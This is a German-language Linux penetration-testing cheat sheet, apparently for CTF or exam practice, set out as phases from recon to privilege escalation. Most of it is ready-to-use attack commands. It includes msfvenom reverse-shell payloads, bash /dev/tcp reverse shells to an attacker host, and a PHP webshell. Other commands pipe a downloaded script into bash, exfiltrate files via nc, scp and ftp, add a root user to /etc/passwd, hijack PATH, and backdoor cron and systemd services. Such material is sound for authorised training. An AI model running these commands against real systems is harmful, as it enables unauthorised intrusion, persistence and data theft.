# LINUX – Pentesting Cheat Sheet

> **Ablauf:** Recon → Enum (Web/FTP/SSH/DB) → Loot → Initial Access → lokale Enum → PrivEsc → Flags.
> **Zwei-User-Prinzip:** keine User-Flag → **zweiter User** existiert (`cat /etc/passwd`, `ls /home`).
> **Cracking/Wordlists/gobuster/john** → siehe **Teil 3 (Cracking & Enumeration)**.
> **Immer `ls -la`** (versteckte Dateien!). **Nur `python3`**, nicht `python`.

---

## 1. Recon

```bash
nmap -p- <IP>                      # alle Ports
nmap -sCV -p <ports> <IP>          # Version + Default-Skripte
nmap -sV -oX f.xml <IP> ; searchsploit --nmap f.xml   # Exploit-Suche
```
**Ports:** 21 FTP · 22 SSH · 80/8080 HTTP · 3306 MySQL · 5432 Postgres · 139/445 Samba

---

## 2. Enumeration (extern)

### Web (80/8080) – höchste Prio
```bash
whatweb http://<IP>
curl -s http://<IP> | grep -iE "comment|todo|user|pass|version"   # Lore/Quelltext
curl http://<IP>/robots.txt
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
```
**Checkliste:** Team-/Namen-Seiten (→ Usernamen!) · `/admin`, Login → **Default Creds** · Version googeln · **Ordnernamen nie raten → gobuster** · Upload/`?file=`-Parameter (LFI).

### FTP (21)
```bash
ftp <IP>          # anonymous / admin / root / test  ->  get / mget *
nmap -p 21 --script ftp-anon <IP>
```

### SSH (22) – niedrige Prio OHNE Creds, TOP mit Creds
```bash
ssh <user>@<IP>                    # gefundenes PW gegen JEDEN plausiblen User testen!
ssh -i id_rsa <user>@<IP>          # gefundener Key
```
> **Password-Reuse:** Klartext-PW aus Web/Backup/DB → gegen SSH mit Namen aus der Lore.

### Datenbanken / weitere
```bash
mysql -h <IP> -u <user> -p         # DB-Client (NICHT nc!) -> show databases; use x; show tables;
snmpwalk -v2c -c public <IP>       # SNMP oft Gold
dig axfr @<IP> <domain>            # DNS Zone Transfer
```

---

## 3. Initial Access

### msfvenom – Linux / Web-Payloads
```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<KALI> LPORT=4444 -f elf -o s.elf
msfvenom -p php/reverse_php LHOST=<KALI> LPORT=4444 -f raw -o s.php
```
### Reverse Shells
```bash
nc -lvnp 4444                       # Listener auf Kali
# auf Ziel (bash):
bash -i >& /dev/tcp/<KALI>/4444 0>&1
# PHP-Webshell (upload -> aufrufen):
<?php system($_GET['c']); ?>        # dann ?c=id
```
### File Transfer (mehrere Wege – falls einer blockiert ist)
```bash
# --- 1. HTTP (Standard) ---
# Kali:  python3 -m http.server 80
wget http://<KALI>/s.elf          # oder: curl -O http://<KALI>/s.elf
curl http://<KALI>/shell.sh | bash

# --- 2. FTP ---
# Kali (FTP-Server starten):
sudo apt install python3-pyftpdlib      # falls nötig
python3 -m pyftpdlib -p 21 -w           # -w = Schreibrecht (Upload vom Ziel)
# Ziel (nicht-interaktiv holen):
wget ftp://<KALI>/s.elf
curl -O ftp://anonymous:x@<KALI>/s.elf
# ODER interaktiv:  ftp <KALI>  ->  get s.elf / put loot.txt

# --- 3. SCP (wenn SSH läuft) ---
scp s.elf user@<IP>:/tmp/                 # hochladen
scp user@<IP>:/home/user/notes.txt .      # runterladen (exfil)

# --- 4. netcat (nur wenn erlaubt – Prüfung fragt oft OHNE nc) ---
# Kali:  nc -lvnp 9001 > loot.txt         # Ziel:  nc <KALI> 9001 < loot.txt

# --- 5. Fallback ohne Tools: base64-copy/paste ---
base64 -w0 datei                          # Ausgabe kopieren -> auf Kali: echo '<b64>' | base64 -d > datei
```
> **Exfil (Dateien RAUS vom Ziel):** FTP-Server mit `-w`, oder `scp`, oder `curl -T datei ftp://<KALI>/`.

### Troubleshooting (Exploit läuft nicht)
- Python-Exploit? → *was schickt er* → mit `curl` nachbauen · msf-Modul vorhanden?
- GitHub? → **precompiled** suchen · **Target Linux** setzen · Detail: `/` am URL-Ende testen

---

## 4. Lokale Enumeration (nach der Shell)

```bash
id ; whoami ; hostname ; uname -a
cat /etc/passwd                    # welche User? (zweiter User!)
ls -la /home/*
ls -la ~ ; cat ~/.bash_history     # cmd history!
ls -la /opt /var/www /var/backups  # was liegt rum?
grep -rin -E "pass|pwd|cred|api" /var/www /opt /home 2>/dev/null
find / -name "id_rsa" -o -name "*.kdbx" 2>/dev/null
```
**pspy** (Prozesse/Cron live, ohne root) – Architektur wählen:
```bash
# 64-bit: pspy64 · 32-bit: pspy32 · "s"-Suffix = small/static
wget https://github.com/DominicBreuker/pspy/releases/download/v1.2.1/pspy64
chmod +x pspy64 ; ./pspy64
```
**LinPEAS:** `curl http://<KALI>/linpeas.sh | sh`

---

## 5. Privilege Escalation

**Prüfreihenfolge (Quick Wins):**
```bash
sudo -l                                  # (1) erlaubte sudo-Befehle -> GTFOBins
find / -perm -4000 -type f 2>/dev/null   # (2) SUID -> GTFOBins
cat ~/.bash_history                      # (3) history
crontab -l ; ls -la /etc/cron* ; ./pspy64   # (4) Cron/Timer
find / -name "*.service" -writable 2>/dev/null   # (5) beschreibbare Services
uname -a                                 # (6) Kernel (letzte Option!)
```

### sudo -l → GTFOBins (https://gtfobins.github.io)
```bash
sudo su ; sudo bash ; sudo sh
sudo python3 -c 'import pty;pty.spawn("/bin/bash")'
sudo find . -exec /bin/bash \; -quit
sudo nmap --interactive        # danach: !sh
sudo vim -c ':!/bin/bash'
```

### SUID-Binaries ausnutzen
```bash
find / -exec /bin/bash -p \;                      # find mit SUID
python3 -c 'import os;os.setuid(0);os.system("/bin/bash")'
# ungewöhnliches SUID-Binary? -> auf gtfobins nachschlagen (SUID-Abschnitt)
```

### sudo auf ein Skript → PATH-Hijacking  ⭐
**Trigger:** `sudo -l` erlaubt ein **Skript**, das ein Programm **ohne absoluten Pfad** aufruft
(z. B. `date`, `ps`, `mysqldump` statt `/usr/bin/date`) – via `os.system`/`os.popen`/Backticks.
```bash
# 1. Fake-Binary bauen (Name = das aufgerufene Kommando, z. B. "date")
echo -e '#!/bin/bash\n/bin/bash' > /tmp/date
chmod +x /tmp/date
# 2. PATH so setzen, dass /tmp zuerst kommt
export PATH=/tmp:$PATH
# 3. Skript MIT sudo starten -> es findet /tmp/date -> root-Shell
sudo /usr/bin/python3 /opt/scripts/backup.py
```
> **⚠️ env_reset / secure_path-Falle:** `sudo -l` zeigt oft `env_reset` + `secure_path`.
> Das putzt die Umgebung **beim sudo-Start** → ein PATH-Hijack auf das *sudo-Kommando selbst* wirkt NICHT.
> Es funktioniert **nur**, wenn das **Skript intern** eine Sub-Shell aufmacht (`os.system`/`os.popen` ohne Pfad) –
> denn diese Sub-Shell erbt deinen manipulierten PATH. Genau darum Skript IMMER erst **lesen** (`cat`).

### Beschreibbare /etc/passwd (klassischer Vektor!)
```bash
ls -la /etc/passwd                 # bin ich Owner / schreibbar?
openssl passwd -1 -salt x pass123   # -> Hash erzeugen
# Zeile anhängen: eigener root-User (uid 0):
echo 'hacker:$1$x$<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker    # Passwort: pass123  -> root
```

### Cron / beschreibbares Skript
```bash
echo 'bash -i >& /dev/tcp/<KALI>/4444 0>&1' >> /pfad/skript.sh
```

### Beschreibbare Service-Datei
```bash
echo 'ExecStart=/bin/bash -c "bash -i >& /dev/tcp/<KALI>/4444 0>&1"' > /etc/systemd/system/<svc>.service
systemctl daemon-reload ; systemctl restart <svc>
```

---

## 6. Base64 (Linux)
```bash
echo -n 'Text' | base64            # -n = kein Newline!
echo '<b64>' | base64 -d
```

## 7. Proof / Abgabe
```bash
id ; ip a
cat ~/user.txt ; cat /root/root.txt
```
Doku pro Lücke: **Beschreibung → Risiko → Walkthrough**.
Bsp. Risiko: *`sudo`-Skript ruft Binary ohne absoluten Pfad auf → PATH-Hijacking → root.*
